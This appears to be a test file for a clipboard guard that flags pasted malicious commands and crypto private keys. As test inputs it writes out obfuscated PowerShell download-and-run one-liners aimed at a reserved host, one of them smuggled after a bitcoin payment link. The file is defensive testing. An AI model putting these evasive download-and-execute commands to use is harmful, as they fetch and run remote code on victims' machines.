// Copyright 2026 The SafetyCatch Authors
// SPDX-License-Identifier: Apache-2.0
//
// 0.5.4, from the third audit (multi-agent code review, 2026-12-15):
// - copies from a private (Incognito / InPrivate) browser window were never checked;
// - a payment link in front of a command skipped the command check;
// - "gcm(" written without a space was dropped by the pre-filter;
// - text cut by the helper was reported as clean;
// - Solana secret keys were not recognised.
// Commands are harmless (reserved hosts); keys are generated at test time.

import assert from 'node:assert/strict';
import { generateKeyPairSync } from 'node:crypto';
import { test } from 'node:test';

import { ClipboardGuard } from '../src/core/clipboard-guard.ts';
import { FORMAT_CLOUD, FORMAT_EXCLUDE, FORMAT_HISTORY } from '../src/core/clipboard-policy.ts';
import { isBareAddress, isPrivateKey, isSolanaSecret } from '../src/core/crypto-clip.ts';
import { looksLikeCommand } from '../src/core/prefilter.ts';
import { clip, config, FakeClock, Recorder } from './helpers.ts';

const SEGWIT = 'bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4';
const IEX = ['ie', 'x'].join('');
const IRM = ['ir', 'm'].join('');
const PS_DOWNLOAD_RUN = `${IEX}(${IRM}('https://example.test/a'))`;

function guard(rec: Recorder, clock: FakeClock, mode: 'neutralize' | 'warn' = 'neutralize') {
  return new ClipboardGuard({ analyze: rec.analyze, setClipboardText: rec.setClipboardText, notify: rec.notify, log: rec.log, now: clock.now, config: () => config({ mode }), locale: () => 'en', report: () => undefined });
}

test('a command copied in a private browser window (history = 0, cloud = 0, no "exclude") is checked and removed', async () => {
  const rec = new Recorder();
  const clock = new FakeClock();
  const g = guard(rec, clock);
  const event = clip(`powershell -w hidden -c "${PS_DOWNLOAD_RUN}"`, { formats: ['UnicodeText', FORMAT_HISTORY, FORMAT_CLOUD], historyAllowed: false, cloudAllowed: false });
  const out = await g.handle(event);
  assert.equal(out.action, 'neutralized');
  assert.equal(await g.restore(), 'nothing', 'no copy of private-window text is kept to be put back');
  assert.ok(!rec.everythingWritten().includes('example.test'));
});

test('content with the "exclude from monitoring" marker is still not read', async () => {
  const rec = new Recorder();
  const g = guard(rec, new FakeClock());
  const event = clip(`powershell -c "${PS_DOWNLOAD_RUN}"`, { formats: ['UnicodeText', FORMAT_EXCLUDE, FORMAT_HISTORY, FORMAT_CLOUD], historyAllowed: false, cloudAllowed: false });
  assert.equal((await g.handle(event)).action, 'private');
});

test('a payment link with a command after it is treated as the command', async () => {
  const g = guard(new Recorder(), new FakeClock());
  const out = await g.handle(clip(`bitcoin:${SEGWIT}/;${PS_DOWNLOAD_RUN}`));
  assert.equal(out.action, 'neutralized');
});

test('an ordinary payment link and a bare address still go to the wallet watch', async () => {
  const g = guard(new Recorder(), new FakeClock());
  assert.equal((await g.handle(clip(`bitcoin:${SEGWIT}?amount=0.1&label=Shop`, { seq: 1 }))).action, 'coin');
  assert.equal((await g.handle(clip(SEGWIT, { seq: 2 }))).action, 'coin');
  assert.ok(isBareAddress(` ${SEGWIT} `));
  assert.ok(!isBareAddress(`bitcoin:${SEGWIT}`));
});

test('a wildcard command lookup written as a call passes the pre-filter', () => {
  const G = ['g', 'cm'].join('');
  const text = `.(${G}('i?x'))(.(${G}('i*e-r*d'))('https://example.test/a'))`;
  const r = looksLikeCommand(text);
  assert.ok(r.pass, JSON.stringify(r));
});

test('text the helper had to cut is "could not check", not clean', async () => {
  const g = guard(new Recorder(), new FakeClock());
  const out = await g.handle(clip('a '.repeat(200_000), { truncated: true, chars: 400_100 }));
  assert.equal(out.action, 'unchecked');
});

test('a Solana secret key (seed followed by its own public key) is recognised; a signature-like value is not', () => {
  const { privateKey, publicKey } = generateKeyPairSync('ed25519');
  const seed = privateKey.export({ format: 'der', type: 'pkcs8' }).subarray(-32);
  const pub = publicKey.export({ format: 'der', type: 'spki' }).subarray(-32);
  const secret = base58(Buffer.concat([seed, pub]));
  assert.ok(isSolanaSecret(secret), secret);
  assert.ok(isPrivateKey(secret));
  const other = generateKeyPairSync('ed25519').publicKey.export({ format: 'der', type: 'spki' }).subarray(-32);
  assert.ok(!isSolanaSecret(base58(Buffer.concat([seed, other]))));
  assert.ok(!isSolanaSecret('4Nd1mBQtrMJVYVfKf2PJy9NZUZdTAsp7D4xWLs4gDB4T'));
});

function base58(bytes: Buffer): string {
  const ALPHABET = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';
  let n = BigInt(`0x${bytes.toString('hex') || '0'}`);
  let out = '';
  while (n > 0n) {
    out = ALPHABET[Number(n % 58n)] + out;
    n /= 58n;
  }
  for (const b of bytes) {
    if (b !== 0) break;
    out = `1${out}`;
  }
  return out;
}
